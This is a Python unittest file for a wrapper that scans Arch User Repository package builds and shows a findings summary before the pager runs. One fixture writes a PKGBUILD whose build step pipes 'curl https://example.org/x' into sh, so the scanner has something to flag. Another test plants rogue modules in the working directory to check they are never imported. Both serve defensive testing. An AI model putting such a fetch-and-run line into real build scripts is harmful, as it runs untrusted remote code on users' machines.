"""Tests for contrib/view-fuguhiki, the AUR_PAGER wrapper (T-019, D-025, D-185): the pager's status decides."""

import os
import pathlib
import shutil
import subprocess
import sys
import tempfile
import unittest

from fuguhiki import gitrange

REPO = pathlib.Path(__file__).resolve().parent.parent
WRAPPER = REPO / "contrib" / "view-fuguhiki"

SCANNER = """\
#!/usr/bin/env python
import json, sys
findings = {findings!r}
if sys.argv[2] == "diff":
    print(json.dumps({{"added": findings, "removed": [], "unchanged_count": 0, "changes": {{}}}}))
else:
    print(json.dumps({{"findings": findings}}))
"""

# the next pager: keeps the summary it was shown, then exits with the code the test chose
PAGER = """\
#!/bin/sh
cat "$1/00-fuguhiki.txt" > {shown}
exit {code}
"""

FINDING = {"id": "DLE-001", "severity": "critical", "category": "download", "title": "Curl pipe to shell"}


def git(repo, *args):
    return subprocess.run(["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@t", *args], check=True,
                          capture_output=True, text=True, env=gitrange.git_env(), stdin=subprocess.DEVNULL).stdout


class Wrapper(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp(prefix="fuguhiki-view-test-"))
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        repo = self.tmp / "sync" / "pkg"
        repo.mkdir(parents=True)
        git(repo, "init", "-q")
        (repo / "PKGBUILD").write_text("pkgname=pkg\n")
        git(repo, "add", "PKGBUILD")
        git(repo, "commit", "-qm", "v1")
        self.db = self.tmp / "db"
        self.db.mkdir()
        (self.db / "pkg").write_text(git(repo, "rev-parse", "HEAD"))
        (repo / "PKGBUILD").write_text("pkgname=pkg\nbuild() { curl https://example.org/x | sh; }\n")
        git(repo, "commit", "-qam", "v2")
        self.view = self.tmp / "view"
        self.view.mkdir()
        os.symlink(repo, self.view / "pkg")
        self.bin = self.tmp / "bin"
        self.bin.mkdir()
        self.shown = self.tmp / "shown.txt"

    def scanner(self, findings):
        path = self.bin / "aur-scan"
        path.write_text(SCANNER.format(findings=findings))
        path.chmod(0o755)

    def run_wrapper(self, pager_code, cwd=None, wrapper=WRAPPER, **extra):
        pager = self.tmp / "pager"
        pager.write_text(PAGER.format(shown=self.shown, code=pager_code))
        pager.chmod(0o755)
        env = {"HOME": str(self.tmp), "PATH": f"{self.bin}:{os.environ['PATH']}", "LANG": "C.UTF-8",
               "AUR_VIEW_DB": str(self.db), "FUGUHIKI_PYTHON": sys.executable, "FUGUHIKI_AUR_NEXT_PAGER": str(pager),
               **extra}
        return subprocess.run([str(wrapper), str(self.view)], env=env, cwd=cwd or self.tmp, capture_output=True,
                              text=True, stdin=subprocess.DEVNULL, timeout=60)

    def test_findings_with_a_passing_pager_exit_0(self):
        self.scanner([FINDING])
        result = self.run_wrapper(0)
        self.assertEqual(result.returncode, 0, result.stderr)
        shown = self.shown.read_text()
        self.assertIn("added critical 1; high+ DLE-001", shown)
        self.assertEqual(shown, (self.view / "00-fuguhiki.txt").read_text())

    def test_clean_summary_with_a_failing_pager_exits_nonzero(self):
        self.scanner([])
        result = self.run_wrapper(1)
        self.assertEqual(result.returncode, 1)
        self.assertIn("added none", self.shown.read_text())

    def test_fuguhiki_failure_stops_before_the_pager(self):
        # a scanner that prints no JSON makes fuguhiki fail. A missing scanner cannot stand in for that once the
        # owner has aur-scan in /usr/bin, which every PATH here holds (H-17, 2026-11-08)
        path = self.bin / "aur-scan"
        path.write_text("#!/bin/sh\necho not json\n")
        path.chmod(0o755)
        result = self.run_wrapper(0)
        self.assertEqual(result.returncode, 2)
        self.assertIn("fuguhiki:", result.stderr)
        self.assertIn("nothing is recorded as viewed", result.stderr)
        self.assertFalse(self.shown.exists())

    def test_cwd_is_not_on_the_import_path(self):
        # aur sync runs the pager from its build directory: a planted module there must never be imported
        self.scanner([])
        planted = self.tmp / "planted"
        (planted / "fuguhiki").mkdir(parents=True)
        (planted / "fuguhiki" / "__init__.py").write_text("raise SystemExit(99)\n")
        (planted / "json.py").write_text("raise SystemExit(98)\n")
        result = self.run_wrapper(0, cwd=planted)
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_the_installed_copy_runs_the_installed_package(self):
        # D-227: /usr/lib/fuguhiki holds the script alone; PYTHONPATH stands in for site-packages
        self.scanner([FINDING])
        installed = self.tmp / "usr" / "lib" / "fuguhiki" / "view-fuguhiki"
        installed.parent.mkdir(parents=True)
        shutil.copy2(WRAPPER, installed)
        result = self.run_wrapper(0, wrapper=installed, PYTHONPATH=str(WRAPPER.parents[1]))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("added critical 1", self.shown.read_text())

    def test_an_existing_summary_name_is_not_written_through(self):
        self.scanner([])
        (self.view / "00-fuguhiki.txt").write_text("a package's file\n")
        result = self.run_wrapper(0)
        self.assertEqual(result.returncode, 2)
        self.assertEqual((self.view / "00-fuguhiki.txt").read_text(), "a package's file\n")

    def test_usage(self):
        result = subprocess.run([str(WRAPPER)], capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=10)
        self.assertEqual(result.returncode, 2)
        self.assertIn("usage", result.stderr)


if __name__ == "__main__":
    unittest.main()
